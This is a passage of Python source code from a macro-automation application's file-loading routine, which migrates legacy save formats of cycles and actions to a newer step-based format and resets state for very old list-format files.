                                    "cycle_index": idx,
                                    "interval_mode": "fixed",
                                    "interval": 0.0,
                                    "loop_mode": "once",
                                    "loop_count": 1
                                })
                        except:
                            pass

                # Migration: synthesize global_sequence from legacy global_cycles for old save files
                if not self.global_sequence and self.global_cycles:
                    self.global_sequence = [
                        {"type": "cycle", "cycle_index": gc.get("cycle_index", 0)}
                        for gc in self.global_cycles
                    ]

                # Convert coords back to tuples
                for aid, act in self.actions.items():
                    if "coords" in act:
                        act["coords"] = self._coords_from_file(act, act["coords"])
                        
                # Migrate legacy data formats (extremely legacy)
                for cyc in self.cycles:
                    if "action_ids" not in cyc and "actions" in cyc:
                        # BUG (found via save/load round-trip testing): this used to fire for
                        # EVERY cycle, not just genuinely ancient ones - the current step-dict
                        # format also has "actions" with no "action_ids", so this block treated
                        # each modern step (a plain {"action_id": ..., "interval": ...} reference,
                        # or a {"type": "trigger"/"variable_edit"/"trigger_end"} marker) as if it
                        # were a full legacy action object, generated a brand-new fake id for it,
                        # and stuffed the *step dict itself* into self.actions under that id -
                        # silently replacing every real action reference with a garbage pool entry
                        # missing "type"/"coords", corrupting every saved macro on the next load.
                        # Only genuinely pre-overhaul saves embed full action objects (type+coords)
                        # directly in cyc["actions"] with no "action_id" wrapper - detect that
                        # specifically instead of assuming every "actions"-without-"action_ids"
                        # cycle needs this treatment.
                        is_legacy_embedded_format = any(
                            isinstance(act, dict) and "action_id" not in act
                            and act.get("type") not in ("trigger", "variable_edit", "trigger_end",
                                                         "record_group_start", "record_group_end")
                            for act in cyc["actions"]
                        )
                        if not is_legacy_embedded_format:
                            continue
                        # Before the recent UI overhaul, actions were stored directly inside cycles
                        # We must extract them to self.actions if they don't have an ID
                        extracted_action_ids = []
                        for act in cyc["actions"]:
                            if "coords" in act:
                                act["coords"] = self._coords_from_file(act, act["coords"])
                            aid = act.get("id", str(_uuid.uuid4()))
                            act["id"] = aid
                            self.actions[aid] = act
                            if aid not in self.action_order:
                                self.action_order.append(aid)
                            extracted_action_ids.append(aid)
                        cyc["action_ids"] = extracted_action_ids
                        # We don't delete cyc["actions"] yet because we will overwrite it below!
                        
                # Migrate action_ids to new step dicts format (Current Update)
                for cyc in self.cycles:
                    if "action_ids" in cyc:
                        new_actions = []
                        for aid in cyc["action_ids"]:
                            act = self.actions.get(aid, {})
                            step = {
                                "action_id": aid,
                                "interval": act.get("interval", 1.0),
                                "interval_unit": act.get("interval_unit", "s"),
                                "interval_mode": act.get("interval_mode", "fixed"),
                                "interval_min": act.get("interval_min", 0.5),
                                "interval_max": act.get("interval_max", 2.0),
                                "interval_min_unit": act.get("interval_min_unit", "s"),
                                "interval_max_unit": act.get("interval_max_unit", "s"),
                                "loop_mode": act.get("loop_mode", "count"),
                                "loop_count": act.get("loop_count", 1) if act.get("loop_mode") == "count" else act.get("loops", 1),
                                "loop_duration": act.get("loop_duration", 60.0),
                                "loop_duration_unit": act.get("loop_duration_unit", "s")
                            }
                            new_actions.append(step)
                        cyc["actions"] = new_actions
                        del cyc["action_ids"]
                        
            elif isinstance(data, list):
                # Extremely legacy format
                # A list-format file is still a complete macro definition. Keeping the current
                # pool/settings here mixed unrelated actions from the previously-open macro into
                # the legacy file on its next save.
                self.actions = {}
                self.action_order = []
                self.conditions = []
                self.global_monitors = []
                self.global_cycle_order = "1"
                self.global_cycles = []
                self.global_sequence = []
                self.global_loop_mode = "infinite"
                self.global_loop_count = 1
                self.global_loop_duration = 60.0
                self.global_loop_duration_unit = "s"
                self.apply_run_behavior({})   # 아주 옛 목록 파일: 실행 중 동작은 모두 기본값을 따른다
                self.variables = {}
                self.variable_initial = {}
                self.per_pc_variables = []
                self.created_with = ""
                self.saved_with = ""
                self.inputs = []
                self.current_cycle_idx = 0
                self.loaded_schema_version = 0
                self.cycles = data
                for cyc in self.cycles:
                    if "actions" in cyc:
                        new_actions = []
                        for act in cyc["actions"]:
                            if "coords" in act:
                                act["coords"] = self._coords_from_file(act, act["coords"])
                            aid = str(_uuid.uuid4())
                            act["id"] = aid
                            self.actions[aid] = act
                            self.action_order.append(aid)
                            
                            step = {
                                "action_id": aid,
                                "interval": act.get("interval", 1.0),
                                "interval_unit": act.get("interval_unit", "s"),
                                "interval_mode": act.get("interval_mode", "fixed"),
                                "interval_min": act.get("interval_min", 0.5),
                                "interval_max": act.get("interval_max", 2.0),
                                "interval_min_unit": act.get("interval_min_unit", "s"),
                                "interval_max_unit": act.get("interval_max_unit", "s"),
                                "loop_mode": act.get("loop_mode", "count"),
                                "loop_count": act.get("loop_count", 1) if act.get("loop_mode") == "count" else act.get("loops", 1),
                                "loop_duration": act.get("loop_duration", 60.0),
                                "loop_duration_unit": act.get("loop_duration_unit", "s")
                            }
                            new_actions.append(step)
                        cyc["actions"] = new_actions
                        if "action_ids" in cyc:
                            del cyc["action_ids"]
            # Restore whichever cycle tab was selected when saved (falls back to 0 if the file
            # predates this field, or if the cycle count no longer covers that index).
            if not (0 <= getattr(self, "current_cycle_idx", 0) < len(self.cycles)):
                self.current_cycle_idx = 0
            # Loading and undo can replace names without changing the number of actions. The
            # size-only cache check cannot detect that case, so force a rebuild before the next
            # captured or scripted action asks for a unique name.
            self.invalidate_action_name_cache()
            # 방금 불러온 내용 = 저장된 상태. 이걸 안 하면 파일을 열자마자 "저장 안 한 변경"으로
            # 잡혀서 종료할 때마다 확인창이 뜬다.
            self.mark_saved()
            return True
        return False
